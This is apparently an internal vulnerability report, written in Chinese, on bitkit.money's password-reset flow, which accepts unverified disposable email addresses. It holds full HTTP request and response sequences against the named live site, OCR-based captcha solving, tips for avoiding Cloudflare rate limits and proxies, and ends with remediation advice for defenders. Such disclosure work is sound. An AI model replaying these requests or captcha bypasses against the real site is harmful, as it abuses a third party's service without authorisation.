# bitkit.money：/lostpass/ 重置链对「一次性自建邮箱」完全开放

## 一句话结论

匿名 `create_bid` 用任意邮箱前缀 `cf6` 建单，即自动建出 WordPress 账号并把该邮箱当作账号真实邮箱；同一会话再打 `lostpass1`，服务端不校验邮箱归属，直接向该邮箱投递含明文 `user_id` + `recovery_hash` 的重置链接。全程无人值守（mail.tm API 收信），即「任意一次性邮箱 → 建号 → 收信 → 拿重置凭据」闭环。

> 关联：kb#28550（create_bid 自助注册并领取 WP 登录态）、kb#28511（/lostpass/ 未注册邮箱回 status_code=3）。
> 本条与二者的区别：**此前只证明「能自建账号」和「能判邮箱是否存在」，本条证明服务端把未验证邮箱当成真实账号邮箱，且真实重置信会投递到该地址，同时链接里的 recovery_hash 明文可取。**

## 前置条件

1. 可编程收件箱：mail.tm（`POST /accounts` 建地址、`POST /token` 取 Bearer）。
2. 直连目标：`requests(trust_env=False)` / `curl --noproxy '*'`。平台 mitm 代理对该目标恒 502，走代理得到 000 假阴性。
3. 串行 ≥1.7s；约 40 发后 Cloudflare 可能回 429 «Just a moment...»。
4. 能解 `captcha_sci`：6 张 50×50 PNG 可匿名下载，按题干目标数字做精确集合匹配（tesseract `--psm 10 -c tessedit_char_whitelist=0123456789`，或 1-NN 模板匹配）。
5. 全程同一个 CookieJar（PHPSESSID / premium_session_id）——`yid` 与 Cookie 强绑定。

## 步骤

### 0) 建一次性收件箱
```http
POST https://api.mail.tm/accounts
Content-Type: application/json

{"address":"<rand>@fldubai.com","password":"<rand>"}
→ 201

POST https://api.mail.tm/token
{"address":"<rand>@fldubai.com","password":"<rand>"}
→ 200 {"token":"<JWT>"}
```
后续请求带 `Authorization: Bearer <token>`。

### 1) 匿名会话取 yid + 验证码题
```http
GET https://bitkit.money/exchange-usdttrcontrol<...>-to-sbprub/ HTTP/1.1
Host: bitkit.money
User-Agent: <桌面 Chrome UA>
```
→ 200，len≈109204；`Set-Cookie: PHPSESSID=...; premium_session_id=...`；表单 action 形如
`.../premium_site_action-create_bid.html?meth=post&yid=<YID>&ynd=0&lang=ru`；题干给出目标数字（本轮 digit=4），页面内 6 个 `<img class="sci_img" data-id="<id>" src="/wp-content/pn_uploads/captcha/<num>_<id>.png">`。

> 路径中的空格是脱敏残留，实际以页面 href 为准。

### 2) 解 captcha_sci
逐张下载 `src` 全路径图片并识别；把「识别值 == 题干数字」的 `data-id` 按页面顺序直接拼接。
```
本轮：qz5=5  jOr=4  tA9=4  N5L=1  A9H=1  Qfa=1（题面 4）
命中 jOr、tA9 → captcha_sci=jOrtA9
```
⚠ 必须用 `src` 全路径下载（文件名带数字前缀）；直接用 `data-id` 拼 URL 会 404。

### 3) create_bid：cf6 前缀即账号名，邮箱即账号邮箱
```http
POST https://bitkit.money/premium_site_action-create_bid.html?meth=post&yid=<YID>&ynd=0&lang=ru HTTP/1.1
Host: bitkit.money
Content-Type: application/x-www-form-urlencoded
X-Requested-With: XMLHttpRequest
Referer: https://bitkit.money/exchange-usdttrcontrol<...>-to-sbprub/
Cookie: <同会话>

direction_id=1382&sum1=201&cfget2=%2B79003334455&cfget3=Sberbank&cfget7=Ivanov%20Ivan
&cf6=<rand>%40fldubai.com&cf9=%40<rand>&not_check_data=1&captcha_sci=jOrtA9
```
→ `200` len=1443
```json
{"status":"success","status_code":0,"url":"https://bitkit.money/hst_<hash>/"}
```
→ 响应头（决定性）：
```
Set-Cookie: wordpress_logged_in_e3a0a73ce992dda4a7d685843640e6f4=<rand>%7C1795181291%7C<pass_frag>%7C<hmac>; ...
Set-Cookie: wordpress_sec_e3a0a73ce992dda4a7d685843640e6f4=<rand>%7C...; path=/wp-content/plugins
Set-Cookie: wordpress_sec_e3a0a73ce992dda4a7d685843640e6f4=<rand>%7C...; path=/wp-admin
```
判据：HTTP 200 + `status_code=0` + 两个 `wordpress_*` cookie；明文 `user_login` **严格等于 cf6 的 @ 前缀**（不是 cf9）。

### 4) 同一会话取 /lostpass/ 的 yid + 题
```http
GET https://bitkit.money/lostpass/ HTTP/1.1
Host: bitkit.money
Cookie: <第 1 步同一 CookieJar>
```
→ 200，len≈67393；`yid=373cf01a8978`；题干 digit=2；6 图判读 `y1n=2 DaO=3 9bs=3 TW1=1 G3s=3 tyO=2` → `captcha_sci=y1ntyO`。

### 5) lostpass1：该邮箱已被当成真实账号邮箱
```http
POST https://bitkit.money/premium_site_action-lostpass1.html?meth=post&yid=373cf01a8978&ynd=0&lang=ru HTTP/1.1
Host: bitkit.money
Content-Type: application/x-www-form-urlencoded
Referer: https://bitkit.money/lostpass/
Cookie: <同会话>

email=<同一个 rand>%40fldubai.com&submit=1&captcha_sci=y1ntyO
```
→ 200，len=1388
```json
{"status":"success","status_code":0,"status_text":"На ваш e-mail выслано письмо с подтверждением","clear":1}
```

判据表：
| status_code | 文案 | 含义 |
|---|---|---|
| `3` | «Ошибка! Этот e-mail не зарегистрирован» | 邮箱未注册（kb#28511 基线） |
| `30` | «Вы не выбрали все изображения каптчи» | 验证码未过 |
| `0` | «На ваш e-mail выслано письмо с подтверждением» | **已按真实账号邮箱处理并真实发信** ← 本条命中 |
| `1` | «Системная ошибка (код: anticsfr)» | yid 跨会话，回第 4 步重取 |

### 6) 收信：拿到重置凭据
```http
GET https://api.mail.tm/messages        Authorization: Bearer <token>
→ 第 1 次轮询 count=1，subject «Восстановление пароля»

GET https://api.mail.tm/messages/<id>
```
正文链接：
```
https://bitkit.money/lostpass/?user_id=<uid>&recovery_hash=<REDACTED>
```
本轮 `user_id=16783`，`recovery_hash` 为明文（入库已脱敏；复现时按实际回显记录，不要写进报告或截图外传）。

## 影响与边界

- **成立**：任意一次性邮箱可无人值守完成「建号 → 收信 → 取得该账号的重置凭据」；注册端（create_bid）与找回端（lostpass1）都不做邮箱归属验证、也没有「先验证邮箱再启用」的环节。
- **成立**：重置链接把 `user_id` 与 `recovery_hash` 放在 URL 明文参数里，可离线保存、可转交（有效期本轮未实测）。
- **未做/不夸大**：本轮未提交新口令、未验证改密后能否登录，因此严格表述为「拿到重置凭据」，不写「已改密 / 已接管」。
- **不构成对既有他人账号的接管**：`create_bid` 对已被占用的 `user_login` 不下发 `wordpress_*` cookie（kb#28550 阴性对照），所以只能拿到「攻击者自己建的该邮箱名下账号」的重置链接。真实风险面是：服务端把**未验证邮箱**当作真实身份，而任意人都能自建这个身份；若业务侧据 `realName`/邮箱做资金或 KYC 决策，则存在信任链缺口。
- 该入口的价值在自动化闭环与「邮箱归属零验证」的定性，定级 medium。

## 常见失败原因

1. **走平台 mitm 代理** → 502 / 000 全阴；必须 `trust_env=False` 或 `--noproxy '*'`。
2. `captcha_sci` 不是精确集合：只选一张、多选、顺序错、填 0 → 一律 `status_code=30`。
3. captcha 图片用 `data-id` 直拼 URL → 404；要用 `src` 全路径。
4. 换了 CookieJar 或复用旧 yid → `anticsfr`（103B），看起来像"接口坏了"。
5. `create_bid` 的 `cf6` 与 `lostpass1` 的 `email` 不一致（大小写、前后空格、plus 别名）→ lostpass 回 `3`，误判"邮箱没注册"。
6. `cf6` 用了已被占用的 `user_login` → 拿不到 `wordpress_*` cookie（这是"账号已存在"，不是漏洞失败）。
7. 串行太快或并发 → Cloudflare 429 «Just a moment...»，退避后恢复。
8. 把 `status_code=1` 当成"邮箱存在"——在 lostpass 侧它是 yid 跨会话错误，与 login 侧语义相反。

## 处置建议（给防守方）

- 注册/建单必须做邮箱归属验证（一次性 token 或验证码），未验证邮箱不得作为找回凭据；
- 找回流程对所有输入统一响应，发送动作异步化并做速率限制；
- 重置链接使用短 TTL、一次性消费、绑定服务端会话与 UA/IP 指纹，不要把 `user_id` + `recovery_hash` 放明文可复制参数；
- 对 `create_bid` 的 `cf6` 做格式与域名策略校验，禁止一次性邮箱域。